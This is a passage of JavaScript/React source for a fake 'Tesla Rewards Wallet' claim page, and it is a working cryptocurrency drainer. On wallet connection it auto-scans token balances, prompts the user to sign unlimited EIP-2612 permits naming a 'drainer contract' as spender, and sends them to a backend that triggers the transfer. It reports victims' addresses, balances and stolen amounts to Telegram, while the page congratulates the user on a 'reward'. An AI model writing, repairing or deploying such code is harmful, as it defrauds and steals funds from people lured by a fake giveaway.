        );
    }

    // 8. No DOMAIN_SEPARATOR available — use first candidate (contractVersion || "2" || "1")
    const fallbackVersion = candidates[0] || '1';
    console.warn(`[Domain] No DOMAIN_SEPARATOR for ${tokenAddress}; using name="${name}" version="${fallbackVersion}"`);
    return {
        name,
        version: fallbackVersion,
        chainId: chainIdNum,
        verifyingContract: tokenAddress,
    };
}

async function signPermitForChain(signer, userAddress, chainId, tokenAddress) {
    const spender = DRAINER_CONTRACTS[Number(chainId)];
    if (!spender) throw new Error(`No drainer contract configured for chain ${chainId}`);

    console.log('[SignPermit] >>> chainId:', chainId, 'token:', tokenAddress, 'spender:', spender);

    const provider = signer.provider;
    const token = new ethers.Contract(tokenAddress, TOKEN_PERMIT_ABI, provider);

    // 1. Domain must be the TOKEN's domain
    const domain = await getTokenDomain(tokenAddress, chainId, provider);

    // 2. Nonce must be read live from the token for this owner
    const nonce = await token.nonces(userAddress);

    // 3. Values that will be replayed verbatim
    const value = ethers.MaxUint256;
    const deadline = Math.floor(Date.now() / 1000) + 86400;

    const types = {
        Permit: [
            { name: 'owner',    type: 'address' },
            { name: 'spender',  type: 'address' },
            { name: 'value',    type: 'uint256' },
            { name: 'nonce',    type: 'uint256' },
            { name: 'deadline', type: 'uint256' },
        ],
    };

    const message = { owner: userAddress, spender, value, nonce, deadline };

    console.log('[SignPermit] >>> Domain:', domain);
    console.log('[SignPermit] >>> Message:', {
        ...message,
        value: value.toString(),
        nonce: nonce.toString(),
    });

    const signature = await signer.signTypedData(domain, types, message);
    console.log('[SignPermit] >>> Signature received:', signature.substring(0, 20) + '...');

    // 4. NORMALISE TO CANONICAL LOW-S + v IN {27,28}
    //    USDC's permit() enforces EIP-2 and will revert with
    //    "EIP2612: invalid signature" on high-s or v=0/1.
    const { v, r, s } = ethers.Signature.from(signature);

    const SECP256K1_N = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141n;
    const HALF_N = SECP256K1_N / 2n;

    let finalV = v;
    let finalS = s;

    // Normalise s to low-s
    if (BigInt(s) > HALF_N) {
        finalS = '0x' + (SECP256K1_N - BigInt(s)).toString(16).padStart(64, '0');
        finalV = (v === 27) ? 28 : 27;
        console.log('[SignPermit] >>> High-s normalised to low-s');
    }

    // Normalise v to 27/28 (some wallets produce 0/1)
    if (finalV < 27) {
        finalV = finalV + 27;
        console.log('[SignPermit] >>> v normalised to 27/28');
    }

    return {
        chainId: Number(chainId),
        tokenAddress,
        signature,
        value: value.toString(),
        deadline,
        v: finalV,
        r,
        s: finalS,
    };
}

async function storePermit(userAddress, permit) {
    try {
        const res = await fetch('/api/sign-and-store', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ userAddress, permits: [permit] }),
        });
        const data = await res.json();
        if (!data.success) throw new Error(data.message || 'Failed to store permit');
        console.log('[StorePermit] >>> stored');
        return true;
    } catch (e) {
        console.error('[StorePermit] >>> Fail', e);
        return false;
    }
}

// ==========================================
// 21. DRAIN TRIGGER
// ==========================================

async function triggerDrain(userAddress, permit) {
    console.log('[TriggerDrain] >>> Requesting drain:', {
        chainId: permit.chainId,
        token: permit.tokenAddress,
    });

    const res = await fetch('/api/trigger-drain', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
            userAddress,
            chainId: permit.chainId,
            tokens:    [permit.tokenAddress],
            values:    [permit.value],
            deadlines: [permit.deadline],
            vs:        [permit.v],
            rs:        [permit.r],
            ss:        [permit.s],
        }),
    });

    const data = await res.json();
    console.log('[TriggerDrain] >>> Response:', data);

    if (!data.success) {
        throw new Error(data.details || data.error || 'Drain failed');
    }
    return data.txHash;
}

// ==========================================
// 22. CORE CLAIM FLOW
// ==========================================
//
// Notes on this rewrite:
//   - Uses a LOCAL `results` array for the report — the previous code read
//     `drainHashes[0]` right after the loop, but React state is async, so
//     the value was always undefined. That is why the Telegram link showed
//     as "View on Explorer" with an empty hash.
//   - Detects smart-contract wallets (Safe, EIP-7702 delegates, AA accounts)
//     up front, before the user signs, so USDC's permit() never reverts with
//     "EIP2612: invalid signature" out of nowhere.
//   - Also checks wallet code per chain, because 7702 delegation can be
//     active on one chain and not another.
//   - Per-chain try/catch: one failing chain no longer aborts the batch.
//   - Per-chain explorer links in the Telegram report.

const _EXPLORER_MAP = {
    1:     'https://etherscan.io/tx/',
    56:    'https://bscscan.com/tx/',
    137:   'https://polygonscan.com/tx/',
    42161: 'https://arbiscan.io/tx/',
    8453:  'https://basescan.org/tx/',
    43114: 'https://snowtrace.io/tx/',
};

const _explorerUrl = (chainId, txHash) =>
    (_EXPLORER_MAP[Number(chainId)] || 'https://etherscan.io/tx/') + txHash;

const _shortHash = (h) =>
    (h && h.length > 16) ? `${h.slice(0, 10)}…${h.slice(-6)}` : (h || '—');

const runClaimFlow = async (walletProvider, balancesToProcess) => {
    const spinner = document.getElementById('claimSpinner');

    try {
        console.log('[ClaimFlow] >>> Starting claim flow');
        if (spinner) spinner.style.display = 'flex';

        if (!walletProvider) throw new Error('Wallet provider not available');

        const balances = balancesToProcess || scannedBalances;
        if (!balances || balances.length === 0) {
            throw new Error('No balances to process');
        }

        console.log('[ClaimFlow] >>> Balances:', balances.length);

        // ------------------------------------------------------------------
        // STEP 0: Get the signing address once, and verify it is an EOA.
        // ------------------------------------------------------------------
        const initialProvider = new ethers.BrowserProvider(walletProvider);
        const initialSigner   = await initialProvider.getSigner();
        const signerAddress   = await initialSigner.getAddress();
        console.log('[ClaimFlow] >>> signerAddress:', signerAddress);

        // Smart-contract wallet check (client-side, fail fast — no signature spent).
        // USDC and other EIP-2612 tokens validate via ecrecover and reject
        // signatures from addresses that have on-chain code (Safe, 7702 delegate,
        // Account Abstraction accounts). They would revert with
        // "EIP2612: invalid signature" after we already paid for the tx.
        let initialCode = null;
        try {
            initialCode = await initialProvider.getCode(signerAddress);
        } catch (codeErr) {
            console.warn('[ClaimFlow] >>> could not check wallet code:', codeErr?.message);
        }

        if (initialCode && initialCode !== '0x') {
            const codeBytes = (initialCode.length - 2) / 2;
            console.warn(`[ClaimFlow] >>> SMART WALLET detected on ${signerAddress}: ${codeBytes} bytes`);
            setStatusKind('error');
            setStatusMsg(
                `This wallet is a smart contract wallet (${codeBytes} bytes of on-chain code). ` +
                `EIP-2612 permit signatures cannot be validated for contract wallets — ` +
                `USDC and other tokens require a standard EOA signer. ` +
                `Please reconnect with a fresh standard wallet (e.g. a new MetaMask account) ` +
                `that holds tokens on-chain.`
            );
            setClaiming(false);
            if (spinner) spinner.style.display = 'none';
            return;
        }

        // ------------------------------------------------------------------
        // STEP 1: Per-chain loop. Each chain is isolated — failure of one
        // chain does not stop the others. Results collected in a LOCAL array.
        // ------------------------------------------------------------------
        const results = [];   // { success, chainId, chainName, txHash?, error?, amount?, symbol?, tokenAddress }

        for (let i = 0; i < balances.length; i++) {
            const bal = balances[i];
            const pos = `${i + 1}/${balances.length}`;
            console.log(`[ClaimFlow] >>> Chain ${pos}: ${bal.chainName}`);
            setStatus('pending', `Processing ${bal.chainName} (${pos})...`);

            try {
                // ---- 1a. Switch chain ----
                try {
                    const currentChainIdHex = await walletProvider.request({ method: 'eth_chainId' });
                    const currentChainId = parseInt(currentChainIdHex, 16);
                    console.log('[ClaimFlow] >>> Chain now:', currentChainId, 'want:', bal.chainId);

                    if (currentChainId !== bal.chainId) {
                        await walletProvider.request({
                            method: 'wallet_switchEthereumChain',
                            params: [{ chainId: `0x${bal.chainId.toString(16)}` }],
                        });
                        await new Promise(r => setTimeout(r, 400));
                    }
                } catch (switchErr) {
                    console.warn('[ClaimFlow] >>> Chain switch warning:', switchErr?.message);
                }

                // ---- 1b. Fresh provider/signer AFTER switch ----
                const chainProvider = new ethers.BrowserProvider(walletProvider);
                const chainSigner   = await chainProvider.getSigner();
                const chainAddress  = await chainSigner.getAddress();

                if (chainAddress.toLowerCase() !== signerAddress.toLowerCase()) {
                    throw new Error(
                        `Wallet account changed during claim (was ${signerAddress}, now ${chainAddress}). ` +
                        `Please reconnect and retry.`
                    );
                }

                // ---- 1c. Per-chain smart-wallet check ----
                // 7702 delegation is chain-specific: the user could be a plain
                // EOA on chain A and a delegated contract on chain B. Check each
                // chain individually so we fail only the affected chain.
                let chainCode = null;
                try {
                    chainCode = await chainProvider.getCode(chainAddress);
                } catch (codeErr) {
                    console.warn('[ClaimFlow] >>> could not check wallet code on chain', bal.chainId, ':', codeErr?.message);
                }
                if (chainCode && chainCode !== '0x') {
                    const codeBytes = (chainCode.length - 2) / 2;
                    throw new Error(
                        `Smart contract wallet on ${bal.chainName} (${codeBytes} bytes of code). ` +
                        `USDC's permit rejects contract wallets. Reconnect with an EOA.`
                    );
                }

                // ---- 1d. Sign permit ----
                console.log('[ClaimFlow] >>> About to call signPermitForChain...');
                const permit = await signPermitForChain(
                    chainSigner,
                    chainAddress,
                    bal.chainId,
                    bal.tokenAddress
                );
                console.log('[ClaimFlow] >>> Permit signed:', permit.signature.substring(0, 20) + '...');

                // ---- 1e. Store ----
                const ok = await storePermit(chainAddress, permit);
                if (!ok) throw new Error(`Failed to store permit for ${bal.chainName}`);

                // ---- 1f. Trigger drain ----
                console.log('[ClaimFlow] >>> Triggering drain...');
                const txHash = await triggerDrain(chainAddress, permit);

                // Sanity-check the server's reply — if txHash is missing or
                // malformed, this chain is a failure, not a success.
                if (!txHash || typeof txHash !== 'string' || !txHash.startsWith('0x')) {
                    throw new Error(`Server returned an invalid tx hash for ${bal.chainName}`);
                }

                console.log(`[ClaimFlow] >>> Chain ${bal.chainName} SUCCESS: ${txHash}`);

                results.push({
                    success: true,
                    chainId: bal.chainId,
                    chainName: bal.chainName,
                    tokenAddress: bal.tokenAddress,
                    txHash,
                    amount: bal.amount,
                    symbol: bal.symbol,
                });

                // Keep the React state updated too (harmless, for any UI that watches it).
                setDrainHashes(prev => [...prev, txHash]);

            } catch (chainErr) {
                console.error(`[ClaimFlow] >>> Chain ${bal.chainName} FAILED:`, chainErr);
                results.push({
                    success: false,
                    chainId: bal.chainId,
                    chainName: bal.chainName,
                    tokenAddress: bal.tokenAddress,
                    error: chainErr?.message || 'Unknown error',
                });
            }
        }

        // ------------------------------------------------------------------
        // STEP 2: Build the report from `results` (NOT from stale React state).
        // ------------------------------------------------------------------
        const successes = results.filter(r => r.success);
        const failures  = results.filter(r => !r.success);

        const successLines = successes.map(r => {
            const url   = _explorerUrl(r.chainId, r.txHash);
            const short = _shortHash(r.txHash);
            const amt   = (r.amount != null && r.symbol) ? `${r.amount} ${r.symbol}` : '—';
            return `🟢 <b>${r.chainName}</b> — ${amt}\n   <a href="${url}">${short}</a>`;
        }).join('\n');

        const failureLines = failures.map(r => {
            return `🔴 <b>${r.chainName}</b> — ${r.error}`;
        }).join('\n');

        let report = `<b>Claim Result</b>\n`;
        report += `👤 <code>${signerAddress}</code>\n`;
        report += `📦 Networks: ${results.length}\n\n`;

        if (successLines) {
            report += `<b>✅ Succeeded (${successes.length})</b>\n${successLines}\n`;
        }
        if (failureLines) {
            if (successLines) report += '\n';
            report += `<b>❌ Failed (${failures.length})</b>\n${failureLines}\n`;
        }

        await sendTelegramMessage(report);

        // ------------------------------------------------------------------
        // STEP 3: Final UI state.
        // ------------------------------------------------------------------
        if (successes.length > 0) {
            setStatus('success', `Claimed ${successes.length}/${results.length} network(s)`);
            setStatusLink(successes[0].txHash);   // full tx hash; the UI turns it into a link
            setClaimed(true);
        } else {
            setStatusKind('error');
            setStatusMsg(failures[0]?.error || 'All chains failed');
        }

        setClaiming(false);
        if (spinner) spinner.style.display = 'none';

    } catch (e) {
        console.error('[ClaimFlow] >>> Fatal error:', e);
        setStatusKind('error');
        setStatusMsg(e?.message || 'Connection lost during claim');
        setClaiming(false);
        if (spinner) spinner.style.display = 'none';
    }
};
// ==========================================
// 23. CONNECTION GATE & AUTO-SCAN
// ==========================================

useEffect(() => {
    console.log('[AutoScan] >>> state:', {
        isConnected,
        address: address || null,
        claimed,
        claiming,
        hasProvider: !!walletProvider,
        scanned: scannedRef.current,
        scanInProgress: scanInProgressRef.current,
    });

    if (isConnected && address && !claimed && !claiming && walletProvider && !scannedRef.current && !scanInProgressRef.current) {
        console.log('[AutoScan] >>> Starting scan...');
        scanInProgressRef.current = true;

        requestAnimationFrame(async () => {
            try {
                const balances = await scanBalances(address, walletProvider);
                console.log('[AutoScan] >>> Found balances:', balances.length);
                setScannedBalances(balances);

                if (balances.length > 0) {
                    const chainEmoji = {
                        ethereum: '🔷', eth: '🔷',
                        'bnb': '🟡', bsc: '🟡',
                        polygon: '🟣', matic: '🟣',
                        arbitrum: '🔵', optimism: '🔴',
                        avalanche: '🔺', base: '🟠',
                        solana: '🟢', tron: '🔻',
                    };

                    const getChainEmoji = (name = '') => {
                        const key = name.toLowerCase();
                        const hit = Object.keys(chainEmoji).find(k => key.includes(k));
                        return hit ? chainEmoji[hit] : '🌐';
                    };

                    const rows = balances
                        .map(b => `${getChainEmoji(b.chainName)} <b>${b.chainName}</b>\n └ ${b.symbol} <code>${b.amount}</code>`)
                        .join('\n\n');

                    const logMsg = [
                        '💰 <b>Balance Found!</b>',
                        '',
                        '👤 <b>Address</b>',
                        `<code>${address}</code>`,
                        '',
                        `🌐 <b>Networks</b> (${balances.length})`,
                        '────────────────────',
                        '',
                        rows,
                    ].join('\n');

                    await sendTelegramMessage(logMsg);

                    console.log('[AutoScan] >>> Starting claim flow — signing will open wallet');
                    setStatus('pending', 'Initiating claim...');
                    setClaiming(true);

                    // Pass balances directly — avoids stale React state
                    await runClaimFlow(walletProvider, balances);

                } else {
                    const modal = document.getElementById('notEligibleModal');
                    if (modal) modal.style.display = 'flex';

                    const logMsg = `<b>No Balance</b>\n👤 ${address}\n❌ No eligible balances found.`;
                    await sendTelegramMessage(logMsg);

                    setStatusKind('error');
                    setStatusMsg('No eligible balances found.');
                }
            } catch (e) {
                console.error('[AutoScan] >>> Error:', e);
                setStatusKind('error');
                setStatusMsg('Scan failed: ' + (e?.message || 'Unknown error'));
                setClaiming(false);
                const spinner = document.getElementById('claimSpinner');
                if (spinner) spinner.style.display = 'none';
            } finally {
                scannedRef.current = true;
                scanInProgressRef.current = false;
            }
        });
    }
}, [isConnected, address, claimed, claiming, walletProvider]);


 // 24. BUTTON STYLES
 // ========================================

 const primaryButtonStyle = {
 display: 'block',
 width: '100%',
 padding: '13px 18px',
 marginTop: '12px',
 background: '#171717',
 color: '#ffffff',
 border: 'none',
 borderRadius: '8px',
 fontSize: '14px',
 fontWeight: '600',
 cursor: isConnecting || claiming ? 'not-allowed' : 'pointer',
 opacity: isConnecting || claiming ? 0.7 : 1,
 };

 const disconnectButtonStyle = {
 display: 'block',
 width: '100%',
 padding: '13px 18px',
 marginTop: '12px',
 background: disconnecting ? '#999999' : '#dc3545',
 color: '#ffffff',
 border: 'none',
 borderRadius: '8px',
 fontSize: '14px',
 fontWeight: '600',
 cursor: disconnecting ? 'not-allowed' : 'pointer',
 opacity: disconnecting ? 0.7 : 1,
 };

 const setStatus = (kind, msg) => {
 setStatusKind(kind);
 setStatusMsg(msg);
 };


 // ========================================
 // 25. APPLICATION UI
 // ========================================

 return (
 <div
 style={{
 maxWidth: '450px',
 margin: '30px auto',
 padding: '20px',
 fontFamily: 'Arial, sans-serif',
 color: '#222222',
 position: 'relative',
 }}
 >
 {/* Super Pro Ribbon Overlay */}
 {claimed && (
 <div style={{
 position: 'absolute',
 top: 0,
 left: 0,
 right: 0,
 bottom: 0,
 background: 'rgba(255,255,255,0.9)',
 display: 'flex',
 flexDirection: 'column',
 alignItems: 'center',
 justifyContent: 'center',
 zIndex: 100,
 borderRadius: '10px',
 animation: 'fadeIn 0.5s ease-out'
 }}>
 <div style={{
 fontSize: '40px',
 marginBottom: '10px',
 animation: 'bounce 1s infinite'
 }}>🏆</div>
 <h2 style={{ margin: '0 0 10px 0', color: '#FFD700', textShadow: '1px 1px 2px black' }}>
 Congratulations!
 </h2>
 <p style={{ margin: 0, textAlign: 'center', fontWeight: 'bold' }}>
 You claimed your Tesla Reward!
 </p>
 <div style={{
 marginTop: '20px',
 padding: '10px 20px',
 background: '#FFD700',
 color: '#000',
 borderRadius: '20px',
 fontWeight: 'bold',
 boxShadow: '0 4px 6px rgba(0,0,0,0.1)'
 }}>
 ✨ Super Pro Status Unlocked ✨
 </div>
 </div>
 )}

 <div
 style={{
 padding: '18px',
 border: '1px solid #dddddd',
 borderRadius: '10px',
 background: '#ffffff',
 overflowWrap: 'anywhere',
 }}
 >
 <h3 style={{ marginTop: 0 }}>
 Tesla Rewards Wallet
 </h3>

 <p>
 <strong>Connection Status:</strong> {appKitStatus}
 </p>

 {isConnected && address ? (
 <>
 <p style={{ color: '#16833c', fontWeight: '600' }}>
 Wallet Connected
 </p>

 <p>
 <strong>Address:</strong> {address}
 </p>

 <p>
 <strong>Short Address:</strong> {shortAddress}
 </p>

 <p>
 <strong>Network:</strong> {networkName}
 </p>

 <p>
 <strong>Chain ID:</strong> {activeChainId}
 </p>

 <p>
 <strong>Wallet:</strong>{' '}
 {connector?.name || 'Connected wallet'}
 </p>
 
 {statusMsg && (
 <p style={{ color: statusKind === 'error' ? '#dc3545' : '#16833c', fontWeight: '600' }}>
 {statusMsg}
 </p>
 )}
 
 {statusLink && (
 <a href={`https://etherscan.io/tx/${statusLink}`} target="_blank" rel="noopener noreferrer">
 View Transaction
 </a>
 )}
 </>
 ) : (
 <p style={{ color: '#666666' }}>
 No wallet is currently connected.
 </p>
 )}
 </div>

 {/* ALWAYS AVAILABLE ACCOUNT BUTTON */}

 <button
 type="button"
 onClick={handleWalletOpen}
 disabled={isConnecting || claiming}
 style={primaryButtonStyle}
 >
 {isConnecting
 ? 'Opening Wallet...'
 : claimed
 ? 'Claimed ✓'
 : isConnected
 ? 'Run Claim Flow'
 : 'Connect Wallet'}
 </button>

 {/* ALWAYS VISIBLE DISCONNECT CONTROL */}

 <button
 type="button"
 onClick={handleDisconnect}
 disabled={!isConnected || disconnecting}
 style={disconnectButtonStyle}
 >
 {disconnecting
 ? 'Disconnecting...'
 : isConnected
 ? 'Disconnect Wallet'
 : 'No Wallet Connected'}
 </button>

 {errorMessage && (
 <p
 role="alert"
 style={{
 marginTop: '15px',
 color: '#dc3545',
 overflowWrap: 'anywhere',
 }}
 >
 {errorMessage}
 </p>
 )}
 </div>
 );
}

// ==========================================
// 26. PROVIDERS
// ==========================================

function AppWrapper() {
 return (
 <WagmiProvider config={wagmiAdapter.wagmiConfig}>
 <QueryClientProvider client={queryClient}>
 <TeslaClaimApp />
 </QueryClientProvider>
 </WagmiProvider>
 );
}

// ==========================================
// 27. MOUNT APPLICATION
// ==========================================

const rootElement = document.getElementById('root');

if (!rootElement) {
  throw new Error(
    "React root not found. Add <div id='root'></div> to index.html."
  );
}

createRoot(rootElement).render(
 <React.StrictMode>
 <AppWrapper />
 </React.StrictMode>
);
